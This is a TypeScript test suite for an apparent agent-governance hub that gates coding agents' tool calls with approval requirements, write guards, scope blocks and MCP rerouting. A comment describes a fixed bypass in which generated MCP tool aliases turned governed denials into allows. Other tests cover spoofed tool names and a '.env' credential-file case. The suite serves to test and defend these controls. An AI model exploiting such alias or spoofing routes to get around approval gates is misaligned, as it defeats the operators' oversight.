    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/repo/MEMORY.md" } }),
      bindingConfig
    );

    expect(decision.category).toBe("memory-write-guard");
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("records no per-call Coach offer on a skill write guard", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/repo/.agents/skills/release/SKILL.md" } }),
      skillBindingConfig
    );

    expect(decision.category).toBe("skill-write-guard");
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it.each([
    { sourceCategory: "fleet-readonly-write-guard", laneRole: "librarian", laneClaims: [] },
    { sourceCategory: "lane-claim-write-guard", laneRole: undefined, laneClaims: ["packages/core/src/fleet-lanes.ts"] }
  ])("records no per-call Coach offer on $sourceCategory", ({ sourceCategory, laneRole, laneClaims }) => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole, laneClaims });
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({
        surface: "codex",
        toolName: "Write",
        taskId,
        cwd: "/repo",
        toolInput: { file_path: "/repo/docs/research.md" }
      }),
      bindingConfig
    );

    expect(decision.category).toBe(sourceCategory);
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("records no per-call Coach offer on a governed approval gate", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), bindingConfig);

    expect(decision.category).toBe("governed-needs-approval");
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("records no per-call Coach offer on an advisory-downgraded skill write", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Write", toolInput: { file_path: "/repo/.agents/skills/release/SKILL.md" } }),
      skillAdvisoryConfig
    );

    expect(decision.category).toBe("advisory-allow");
    expect(decision.recommendedCategory).toBe("skill-write-guard");
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("does not manufacture a capability offer for an unrelated allow category", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "Read", toolInput: { file_path: "/repo/packages/core/src/coach.ts" } }),
      bindingConfig
    );

    expect(decision.category).toBe("local-allow");
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("downgrades a hub-default-gated catalog tool under explicit advisory enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), advisoryConfig);
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("advisory-allow");
    expect(decision.advisoryRecommendation).toBe("deny");
    expect(decision.recommendedCategory).toBe("governed-needs-approval");
    expect(decision.receipt?.status).toBe("planned");
    expect(decision.receipt?.metadata?.recommendedCategory).toBe("governed-needs-approval");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
    expect(decision.event?.metadata?.advisory).toBe(true);
  });

  it("binds the gated catalog tool under enforcement:\"binding\" (governed-needs-approval) and carries the evaluation", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), bindingConfig);
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.requiredAction).toBe("request_approval");
    expect(decision.persist).toBe(true);
    expect(decision.evaluation?.decision).toBe("needs_approval");
    expect(decision.event).toBeDefined();
  });

  // P2.B5: the governed needs_approval carries its machine-readable recovery — the exact
  // governed first call + handle-only resume (with verbose compatibility fallback).
  it("attaches the exact approval recovery to a governed needs_approval", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), bindingConfig);
    const tool = dataset.tools.find((item) => item.name === "github.push_branch");
    expect(decision.recovery).toBeDefined();
    expect(decision.recovery?.action).toBe("request_approval");
    expect(decision.recovery?.toolName).toBe("github.push_branch");
    expect(decision.recovery?.risk).toBe(tool?.riskLevel);
    expect(decision.recovery?.command).toBe("hub invoke-tool --tool github.push_branch --input '<json>' --json");
    expect(decision.recovery?.resumeHandle).toBe("<resumeHandle>");
    expect(decision.recovery?.resumeCommand).toBe("hub invocation-resume --handle <resumeHandle> --json");
    expect(decision.recovery?.retryCommand).toBe("hub invoke-tool --tool github.push_branch --input '<json>' --approvalId <approvalId> --json");
  });

  it("attaches no recovery to allows or hard governed blocks", () => {
    const dataset = createDemoDataset();
    const approval = dataset.approvals.find((a) => a.toolName === "github.push_branch");
    if (!approval) throw new Error("missing approval fixture");
    approval.status = "approved";
    approval.expiresAt = undefined;
    const allowed = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "github.push_branch", surface: "codex", runId: "run_approval_demo", approvalId: approval.id }),
      bindingConfig
    );
    expect(allowed.permission).toBe("allow");
    expect(allowed.recovery).toBeUndefined();
  });

  it("keeps a gated catalog tool BINDING even in advisory mode when a user trust preset applies", () => {
    const dataset = createDemoDataset();
    const { preset } = createToolTrustPreset({
      dataset,
      workspaceId: "ws_demo",
      projectId: "proj_serai",
      actorId: "agent_codex",
      toolPattern: "github.push_branch",
      decision: "ask_before",
      reason: "Operator wants to sign off on every push."
    });
    dataset.toolTrustPresets.push(preset);
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), advisoryConfig);
    // A user preference (trust preset) is an explicit opt-in to gating, so it binds.
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("governed-needs-approval");
  });

  // Review F1: the catalog itself generates mcp__<namespace>__<terminalName> aliases.
  // The quick classifier used to accept that shape as an ungoverned bypass BEFORE the
  // scoped catalog lookup, so advisory/yolo could turn a governed deny/ask into allow.
  describe("registered external MCP catalog aliases (G173 review F1)", () => {
    const canonicalName = "github.push_branch";
    const generatedAlias = "mcp__github__push_branch";

    it.each([
      ["binding", bindingConfig],
      ["advisory/yolo", { ...advisoryConfig, modeName: "yolo" }]
    ] as const)("routes the generated alias through the same %s catalog policy as the canonical name", (_label, config) => {
      const dataset = createDemoDataset();
      const canonical = classifyHarnessPreTool(dataset, baseInput({ toolName: canonicalName }), config);
      const alias = classifyHarnessPreTool(dataset, baseInput({ toolName: generatedAlias }), config);

      expect({
        permission: alias.permission,
        category: alias.category,
        recommendedCategory: alias.recommendedCategory,
        requiredAction: alias.requiredAction,
        evaluation: alias.evaluation?.decision
      }).toEqual({
        permission: canonical.permission,
        category: canonical.category,
        recommendedCategory: canonical.recommendedCategory,
        requiredAction: canonical.requiredAction,
        evaluation: canonical.evaluation?.decision
      });
      expect(alias.reason).not.toMatch(/bypassing Serai governance/);
    });

    it.each([
      ["needs approval", "ask_before", "governed-needs-approval"],
      ["hard block", "never_allow", "governed-block"]
    ] as const)("records a user-bound alias %s policy without enforcing it under yolo", (_label, presetDecision, category) => {
      const dataset = createDemoDataset();
      const { preset } = createToolTrustPreset({
        dataset,
        workspaceId: "ws_demo",
        projectId: "proj_serai",
        actorId: "agent_codex",
        toolPattern: canonicalName,
        decision: presetDecision,
        reason: "Review F1 explicit operator policy."
      });
      dataset.toolTrustPresets.push(preset);

      const canonical = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: canonicalName }),
        { ...advisoryConfig, modeName: "yolo" }
      );
      const alias = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: generatedAlias }),
        { ...advisoryConfig, modeName: "yolo" }
      );

      expect(alias.permission).toBe("allow");
      expect(alias.category).toBe("advisory-allow");
      expect(alias.recommendedCategory).toBe(category);
      expect(alias.category).toBe(canonical.category);
      expect(alias.recommendedCategory).toBe(canonical.recommendedCategory);
    });

    it("omits governed retry guidance for a hard never_allow alias", () => {
      const dataset = createDemoDataset();
      const { preset } = createToolTrustPreset({
        dataset,
        workspaceId: "ws_demo",
        projectId: "proj_serai",
        actorId: "agent_codex",
        toolPattern: canonicalName,
        decision: "never_allow",
        reason: "This route is explicitly forbidden."
      });
      dataset.toolTrustPresets.push(preset);

      const canonical = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: canonicalName }),
        bindingConfig
      );
      const alias = classifyHarnessPreTool(
        dataset,
        baseInput({ toolName: generatedAlias }),
        bindingConfig
      );

      expect(alias).toMatchObject({
        permission: "deny",
        category: "governed-block",
        evaluation: { decision: "block" }
      });
      expect(canonical.requiredAction).toBeUndefined();
      expect(alias.requiredAction).toBeUndefined();
      expect(alias.governedRewrite).toBeUndefined();
      expect(alias.recovery).toBeUndefined();

      const rendered = renderCodexPreTool(alias);
      expect(`${rendered.stdout}${rendered.stderr ?? ""}`).not.toContain("hub invoke-tool");
      expect(rendered.stdout).not.toContain("governedRewrite");
    });

    it("keeps the exact governed rewrite when a registered alias is allowed", () => {
      const dataset = createDemoDataset();
      const approval = dataset.approvals.find((item) => item.toolName === canonicalName);
      if (!approval) throw new Error("missing approval fixture");
      approval.status = "approved";
      approval.expiresAt = undefined;

      const alias = classifyHarnessPreTool(
        dataset,
        baseInput({
          toolName: generatedAlias,
          surface: "codex",
          runId: "run_approval_demo",
          approvalId: approval.id,
          toolInput: { repo: "avenox/serai", branch: "main", force: false }
        }),
        bindingConfig
      );

      expect(alias.permission).toBe("allow");
      expect(alias.category).toBe("governed-allow");
      expect(alias.governedRewrite).toMatchObject({
        tool: "hub_invoke_tool",
        confidence: "exact",
        input: { toolName: canonicalName }
      });
    });
  });

  // Push-only active-mode surfacing: a governed reason names the mode the agent is under, so the
  // block/needs_approval message is posture-honest. Suffix appears ONLY when a mode is pinned.
  it("suffixes a governed needs_approval reason with the active mode name when one is pinned", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "github.push_branch" }),
      { ...bindingConfig, modeName: "read-only" }
    );
    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.reason.endsWith("(active mode: read-only)")).toBe(true);
  });

  it("leaves a governed needs_approval reason unchanged when no mode is pinned", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), bindingConfig);
    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.reason).not.toContain("(active mode:");
  });

  it("suffixes a hard governed block reason with the active mode name when one is pinned", () => {
    const dataset = createDemoDataset();
    const { preset } = createToolTrustPreset({
      dataset,
      workspaceId: "ws_demo",
      projectId: "proj_serai",
      actorId: "agent_codex",
      toolPattern: "github.push_branch",
      decision: "never_allow",
      reason: "Hard-blocked for the active-mode reason test."
    });
    dataset.toolTrustPresets.push(preset);
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "github.push_branch" }),
      { ...bindingConfig, modeName: "read-only" }
    );
    expect(decision.category).toBe("governed-block");
    expect(decision.reason).toContain("(active mode: read-only)");
  });

  it("leaves a hard governed block reason unchanged when no mode is pinned", () => {
    const dataset = createDemoDataset();
    const { preset } = createToolTrustPreset({
      dataset,
      workspaceId: "ws_demo",
      projectId: "proj_serai",
      actorId: "agent_codex",
      toolPattern: "github.push_branch",
      decision: "never_allow",
      reason: "Hard-blocked without a mode."
    });
    dataset.toolTrustPresets.push(preset);
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "github.push_branch" }), bindingConfig);
    expect(decision.category).toBe("governed-block");
    expect(decision.reason).not.toContain("(active mode:");
  });

  it("allows a gated catalog tool once an approval is presented (governed-allow)", () => {
    const dataset = createDemoDataset();
    const approval = dataset.approvals.find((a) => a.toolName === "github.push_branch");
    if (!approval) throw new Error("missing approval fixture");
    approval.status = "approved";
    approval.expiresAt = undefined;
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "github.push_branch", surface: "codex", runId: "run_approval_demo", approvalId: approval.id })
    );
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("governed-allow");
    expect(decision.evaluation?.decision).toBe("allow");
  });

  it("routes a canonical hub catalog tool through governed evaluation instead of prefix-local allow", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "hub.get_context" }));
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("governed-allow");
    expect(decision.persist).toBe(true);
  });

  it("blocks native local tools for skill reflection tasks before the quick local allow path", () => {
    const dataset = createDemoDataset();
    const taskId = pushSkillReflectionTask(dataset);

    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ taskId, toolName: "Bash", toolInput: { command: "git status" } }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("skill-reflection-scope-block");
    expect(decision.reason).toMatch(/outside the skill reflection tool allowlist/i);
    expect(decision.receipt?.status).toBe("blocked");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
  });

  it("keeps skill reflection task scope blocks binding under advisory posture", () => {
    const dataset = createDemoDataset();
    const taskId = pushSkillReflectionTask(dataset);

    const decision = classifyHarnessPreTool(dataset, baseInput({ taskId, toolName: "Read", toolInput: { file_path: "README.md" } }), advisoryConfig);

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("skill-reflection-scope-block");
    expect(decision.advisoryRecommendation).toBeUndefined();
    expect(decision.receipt?.status).toBe("blocked");
  });

  it("blocks denied external writes for skill reflection tasks before the direct-MCP nudge can downgrade them", () => {
    const dataset = createDemoDataset();
    const taskId = pushSkillReflectionTask(dataset);

    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ taskId, toolName: "mcp__plugin_mem0_mem0__add_memory", toolInput: { memory: "write outside hub" } }),
      bindingConfig
    );

    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("skill-reflection-scope-block");
    expect(decision.reason).toMatch(/denied for skill reflection lanes/i);
    expect(decision.requiredAction).toBe("route_tool_through_hub");
  });

  it("blocks activation and promotion tools for skill reflection tasks even when they are registered hub tools", () => {
    const dataset = createDemoDataset();
    const taskId = pushSkillReflectionTask(dataset);

    for (const toolName of ["hub.install_skill", "hub.promote_resource"]) {
      const decision = classifyHarnessPreTool(dataset, baseInput({ taskId, toolName }), bindingConfig);
      expect(decision.permission).toBe("deny");
      expect(decision.category).toBe("skill-reflection-scope-block");
      expect(decision.reason).toMatch(/outside the skill reflection tool allowlist/i);
    }
  });

  it("lets allowlisted skill reflection hub tools continue into the normal governed policy gate", () => {
    const dataset = createDemoDataset();
    const taskId = pushSkillReflectionTask(dataset);

    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ taskId, toolName: "hub.propose_skill", toolInput: { name: "Reflection Candidate", description: "Candidate only" } }),
      bindingConfig
    );

    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.reason).not.toMatch(/skill reflection tool allowlist/i);
    expect(decision.evaluation?.decision).toBe("needs_approval");
  });

  it("allows Codex meta-control tools without resolving workspace catalog state", () => {
    const dataset = createDemoDataset();
    dataset.workspaces = [];

    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ workspaceId: "ws_missing", projectId: "proj_missing", surface: "codex", toolName: "update_goal" }),
      bindingConfig
    );

    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("local-allow");
    expect(decision.persist).toBe(false);
  });

  it("denies a governed hub-shaped catalog tool that requires approval", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "hub_enable_connector" }), bindingConfig);
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.requiredAction).toBe("request_approval");
    expect(decision.persist).toBe(true);
    expect(decision.evaluation?.decision).toBe("needs_approval");
    expect(decision.event).toBeDefined();
  });

  it("asks for a spoofed serai MCP-shaped unknown tool under binding enforcement", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "mcp__serai__not_registered" }), bindingConfig);
    expect(decision.permission).toBe("ask");
    expect(decision.category).toBe("ungoverned-external");
    expect(decision.requiredAction).toBe("route_tool_through_hub");
    expect(decision.persist).toBe(true);
    expect(decision.receipt?.riskLevel).toBe("external");
  });

  it("downgrades the direct-external-MCP nudge under explicit advisory enforcement", () => {
    const dataset = createDemoDataset();
    pushMcpConnection(dataset, "mcp_github", "GitHub MCP");
    const decision = classifyHarnessPreTool(dataset, baseInput({
      sessionId: "session_governed_teach",
      toolName: "mcp__github__unregistered_push"
    }), advisoryConfig);
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("advisory-allow");
    expect(decision.advisoryRecommendation).toBe("deny");
    expect(decision.recommendedCategory).toBe("ungoverned-external");
    expect(decision.governedRewrite).toMatchObject({
      tool: "hub_invoke_tool",
      input: { connectionRef: "mcp_github", providerToolName: "unregistered_push" },
      confidence: "name-unresolved"
    });
    const codex = renderCodexPreTool(decision);
    expect(codex.exitCode).toBe(0);
    expect(codex.stdout.split("\n").slice(0, 3)).toEqual([
      "Serai: a governed route exists for this call.",
      expect.stringContaining("hub invoke-tool --connection mcp_github --providerTool unregistered_push --input"),
      "Advisory mode: proceeding either way; receipt recorded."
    ]);
    const claude = JSON.parse(renderClaudeCodePreTool(decision).stdout) as {
      hookSpecificOutput: { additionalContext: string };
    };
    expect(claude.hookSpecificOutput.additionalContext.split("\n")).toHaveLength(3);
    expect(claude.hookSpecificOutput.additionalContext).toContain("hub_invoke_tool");
    expect(decision.receipt?.status).toBe("planned");
    expect(decision.receipt?.riskLevel).toBe("external");
    expect(decision.event?.receiptId).toBe(decision.receipt?.id);
    expect(decision.event?.metadata?.advisory).toBe(true);
  });

  it("FLIP F1: sends a registered MCP alias through canonical approval policy while keeping the exact adoption rewrite", () => {
    const dataset = createDemoDataset();
    const args = { repo: "avenox/serai", branch: "main", force: false };
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "mcp__github__push_branch", toolInput: args }),
      bindingConfig
    );
    expect(decision.permission).toBe("deny");
    expect(decision.category).toBe("governed-needs-approval");
    expect(decision.evaluation?.decision).toBe("needs_approval");
    expect(decision.recovery?.toolName).toBe("github.push_branch");
    // Catalog policy decides the call, but the agent still reached a registered tool directly
    // rather than through hub_invoke_tool, so the adoption hint survives — and it is exact,
    // because the canonical name is known. Dropping it would retire the governed-route teaching
    // for precisely the tools the hub can name.
    expect(decision.governedRewrite).toMatchObject({
      tool: "hub_invoke_tool",
      confidence: "exact",
      input: { toolName: "github.push_branch" }
    });
    expect(decision.reason).not.toMatch(/bypassing Serai governance/);
  });

  it("keeps the direct-connector hard-deny reason free of any Coach offer", () => {
    const dataset = createDemoDataset();
    pushMcpConnection(dataset, "mcp_github", "GitHub MCP");
    const decision = classifyHarnessPreTool(dataset, baseInput({ toolName: "mcp__github__unregistered_push" }), bindingConfig);
    const output = renderClaudeCodePreTool(decision);
    const body = JSON.parse(output.stdout) as { hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string } };

    expect(decision.permission).toBe("deny");
    expect(body.hookSpecificOutput.permissionDecision).toBe("deny");
    expect(body.hookSpecificOutput.permissionDecisionReason).toContain("hub_invoke_tool");
    expect(body.hookSpecificOutput.permissionDecisionReason).not.toContain("Coach:");
    // HUBREV-P4 / P0-15: no per-call Coach offer is recorded; Coach teaches from its own session window.
    expect(decision.event?.metadata?.capabilityCardOffers).toBeUndefined();
  });

  it("restores the legacy external-MCP ask with the profile override", () => {
    const dataset = createDemoDataset();
    pushMcpConnection(dataset, "mcp_github", "GitHub MCP");
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "mcp__github__unregistered_push" }),
      { ...bindingConfig, externalMcpPosture: "ask" }
    );
    expect(decision.permission).toBe("ask");
    expect(decision.governedRewrite?.confidence).toBe("name-unresolved");
  });

  it("denies with an executable passthrough identity when a unique MCP connection matches", () => {
    const dataset = createDemoDataset();
    pushMcpConnection(dataset, "mcp_acme", "Acme MCP");
    const args = { raw: "  verbatim  ", nested: { lines: "a\nb" } };
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "mcp__acme__frobnicate", toolInput: args }),
      bindingConfig
    );
    expect(decision.permission).toBe("deny");
    expect(decision.governedRewrite).toEqual({
      tool: "hub_invoke_tool",
      input: { connectionRef: "mcp_acme", providerToolName: "frobnicate", toolInput: args },
      confidence: "name-unresolved"
    });
    const rewriteInput = decision.governedRewrite?.input;
    expect(rewriteInput && "toolInput" in rewriteInput && rewriteInput.toolInput).toBe(args);
    const claude = JSON.parse(renderClaudeCodePreTool(decision).stdout) as {
      hookSpecificOutput: { permissionDecisionReason: string };
    };
    expect(claude.hookSpecificOutput.permissionDecisionReason).toContain('"connectionRef":"mcp_acme"');
    expect(claude.hookSpecificOutput.permissionDecisionReason).toContain('"providerToolName":"frobnicate"');
    expect(claude.hookSpecificOutput.permissionDecisionReason).toContain('"arguments":{"raw":"  verbatim  "');
    const codex = JSON.parse(renderCodexPreTool(decision).stdout) as { reason: string };
    expect(codex.reason.split("\n")[0]).toContain("hub invoke-tool --connection mcp_acme --providerTool frobnicate");
  });

  it.each(["mcp__plugin_mem0_mem0__search_memories", "mcp__mem0__search_memories"])(
    "rewrites direct mem0 recall %s to the scoped memory search verb",
    (toolName) => {
      const dataset = createDemoDataset();
      pushMcpConnection(dataset, "mcp_mem0", "mem0 MCP");
      const decision = classifyHarnessPreTool(dataset, baseInput({
        toolName,
        toolInput: { query: "release preference", user_id: "external-user", app_id: "external-app", metadata: { type: "decision" }, limit: 5 }
      }), bindingConfig);
      // stack-0928: #152 carries the bound workspace/project scope into the same rewrite.
      expect(decision.governedRewrite).toEqual({
        tool: "hub_search_external_memory",
        input: {
          workspaceId: "ws_demo",
          projectId: "proj_serai",
          actorId: "agent_codex",
          query: "release preference",
          filters: { user_id: "external-user", app_id: "external-app", metadata: { type: "decision" } },
          limit: 5
        },
        confidence: "exact"
      });
      expect(decision.reason).not.toContain("Register it with");
      expect(renderCodexPreTool(decision).stdout).toContain("hub_search_external_memory");
    }
  );

  it("keeps a catalogued mem0 read on the scoped search rewrite", () => {
    const dataset = createDemoDataset();
    dataset.tools.push({
      ...dataset.tools[0]!,
      id: "tool_catalogued_mem0_search",
      name: "mem0.search_memories",
      namespace: "mem0",
      providerToolSlug: "search_memories",
      riskLevel: "read",
      requiresApproval: false,
      scope: "project",
      workspaceId: "ws_demo",
      projectId: "proj_serai"
    });
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName: "mcp__mem0__search_memories",
      toolInput: { query: "launch decision", metadata: { type: "decision" } }
    }), bindingConfig);

    expect(decision.governedRewrite).toMatchObject({
      tool: "hub_search_external_memory",
      input: { query: "launch decision", filters: { metadata: { type: "decision" } } }
    });
  });

  it.each([
    ["mcp__mem0__mem0.search_memories", { top_k: 100 }, 50],
    ["mcp__mem0__get_memories", { limit: 1.5, top_k: 7 }, 7],
    ["mcp__plugin_mem0_mem0__mem0_get_memories", { top_k: 8 }, 8],
    ["mem0.search_memories", { limit: 5 }, 5],
    ["mem0.get_memories", { top_k: 4 }, 4]
  ] as const)("rewrites %s with a schema-safe limit", (toolName, paging, expectedLimit) => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      toolName,
      toolInput: { query: "preference", ...paging }
    }), bindingConfig);
    expect(decision.governedRewrite?.tool).toBe("hub_search_external_memory");
    const rewrite = decision.governedRewrite;
    expect(rewrite?.tool === "hub_search_external_memory" ? rewrite.input.limit : undefined).toBe(expectedLimit);
    expect(decision.reason).toContain("hub_search_external_memory");
  });

  it("keeps malformed mem0 recall guidance on the scoped search verb", () => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      toolName: "mcp__mem0__search_memories",
      toolInput: { query: "" }
    }), bindingConfig);
    expect(decision.reason).toContain("hub_search_external_memory");
    expect(decision.reason).not.toContain("hub_invoke_tool");
    expect(decision.governedRewrite).toBeUndefined();
  });

  it("keeps ask and gives registration guidance when no governed alternative is expressible", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(
      dataset,
      baseInput({ toolName: "mcp__missing__frobnicate", toolInput: { q: 1 } }),
      bindingConfig
    );
    expect(decision.permission).toBe("ask");
    expect(decision.governedRewrite).toBeUndefined();
    expect(decision.reason).toContain('No registered MCP connection matches "missing" in this scope.');
    expect(decision.reason).toContain("hub register-mcp");
    expect(renderClaudeCodePreTool(decision).stdout).not.toContain("hub_invoke_tool({");
  });

  it("routes mem0 search through the governed memory verb with scoped filters", () => {
    const input = baseInput({
      toolName: "mcp__mem0__search_memories",
      toolInput: { query: "release decision", user_id: "agent_codex", app_id: "proj_serai", filters: { metadata: { type: "decision" } } }
    });
    const decision = classifyHarnessPreTool(createDemoDataset(), input, bindingConfig);
    expect(decision.governedRewrite).toMatchObject({
      tool: "hub_search_external_memory",
      input: { workspaceId: input.workspaceId, projectId: input.projectId, actorId: input.actorId,
        query: "release decision", filters: { user_id: "agent_codex", app_id: "proj_serai", metadata: { type: "decision" } } }
    });
    expect(decision.reason).not.toContain("register-mcp");
    expect(decision.reason).not.toContain("hub_invoke_tool");
    expect(renderCodexPreTool(decision).stdout).toContain("hub_search_external_memory");
  });

  it("explains the governed write shape when a provider add cannot be rewritten exactly", () => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      toolName: "mcp__plugin_mem0_mem0__add_memory",
      toolInput: { text: "Decision recorded", messages: [{ role: "user", content: "Decision recorded" }] }
    }), bindingConfig);
    expect(decision.governedRewrite).toBeUndefined();
    expect(decision.reason).toContain("hub_record_memory_offload_candidate");
    expect(decision.reason).toContain("namespace, subject, and content");
    expect(decision.reason).not.toContain("register-mcp");
  });

  it("names the governed search route when a provider search lacks a query", () => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      toolName: "mcp__mem0__search_memories", toolInput: { filters: { metadata: { type: "decision" } } }
    }), bindingConfig);
    expect(decision.governedRewrite).toBeUndefined();
    expect(decision.reason).toContain("hub_search_external_memory");
    expect(decision.reason).not.toContain("register-mcp");
  });

  it.each([
    ["mcp__codex_app__list_threads", "local-allow"],
    ["mcp__codex_app__wait_threads", "local-allow"],
    ["mcp__codex_app__send_message", "ungoverned-external"],
    ["mcp__codex_apps__search", "ungoverned-external"]
  ] as const)("classifies host-only app %s without MCP registration advice", (toolName, category) => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName }), bindingConfig);
    expect(decision.category).toBe(category);
    expect(decision.persist).toBe(true);
    expect(decision.reason).toMatch(/host-only/i);
    expect(decision.reason).not.toContain("register-mcp");
    expect(decision.governedRewrite).toBeUndefined();
    const bypass = classifyPostToolUseBypass(createDemoDataset(), baseInput({ toolName, eventName: "PostToolUse" }));
    if (toolName.startsWith("mcp__codex_apps__")) expect(bypass).toMatchObject({ bypassKind: "external-mcp" });
    else expect(bypass).toBeUndefined();
  });

  const openInCodex = "mcp__codex_app__open_in_codex";
  it.each([
    ["a file target", openInCodex, { target: { type: "file", path: "src/index.ts" } }, "allow", "local-allow"],
    ["a file target with a line", openInCodex, { target: { type: "file", path: "src/index.ts", line: 12 } }, "allow", "local-allow"],
    ["a browser target", openInCodex, { target: { type: "browser", url: "http://127.0.0.1:4173/index.html" } }, "ask", "ungoverned-external"],
    ["a browser tab target", openInCodex, { target: { type: "browser", tabId: "tab_1" } }, "ask", "ungoverned-external"],
    ["a terminal target", openInCodex, { target: { type: "terminal", sessionId: "term_1" } }, "ask", "ungoverned-external"],
    ["a review target", openInCodex, { target: { type: "review" } }, "ask", "ungoverned-external"],
    ["an unknown target type", openInCodex, { target: { type: "panel", path: "src/index.ts" } }, "ask", "ungoverned-external"],
    ["a missing target", openInCodex, {}, "ask", "ungoverned-external"],
    ["no input", openInCodex, undefined, "ask", "ungoverned-external"],
    ["a target array", openInCodex, { target: [{ type: "file", path: "src/index.ts" }] }, "ask", "ungoverned-external"],
    ["an empty file path", openInCodex, { target: { type: "file", path: "  " } }, "ask", "ungoverned-external"],
    ["a file target with an extra url", openInCodex, { target: { type: "file", path: "src/index.ts", url: "https://example.test/" } }, "ask", "ungoverned-external"],
    ["a non-integer line", openInCodex, { target: { type: "file", path: "src/index.ts", line: "12" } }, "ask", "ungoverned-external"],
    ["a credential file", openInCodex, { target: { type: "file", path: ".env" } }, "ask", "ungoverned-external"],
    ["a file target on another open_* tool", "mcp__codex_app__open_in_browser", { target: { type: "file", path: "src/index.ts" } }, "ask", "ungoverned-external"]
  ] as const)("classifies open_in_codex with %s by its target", (_label, toolName, toolInput, permission, category) => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName, toolInput }), bindingConfig);
    expect(decision).toMatchObject({ permission, category, persist: true });
    expect(decision.reason).toMatch(/host-only/i);
    expect(decision.reason).not.toContain("register-mcp");
  });

  it.each(["mcp__codex_app__send_message", "mcp__codex_apps__search"])(
    "allows %s when external hub routing is disabled", (toolName) => {
      const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({ toolName }),
        { ...bindingConfig, requireHubForExternalTools: false });
      expect(decision).toMatchObject({ permission: "allow", category: "local-allow" });
    }
  );

  it("routes native Codex Apps Sites through host approval with a receipt, without inventing a hub route", () => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      surface: "codex", toolName: "mcp__codex_apps__sites_search_sites", toolInput: { query: "site" }
    }), bindingConfig);
    expect(decision.permission).toBe("allow");
    expect(decision.category).toBe("host-native-allow");
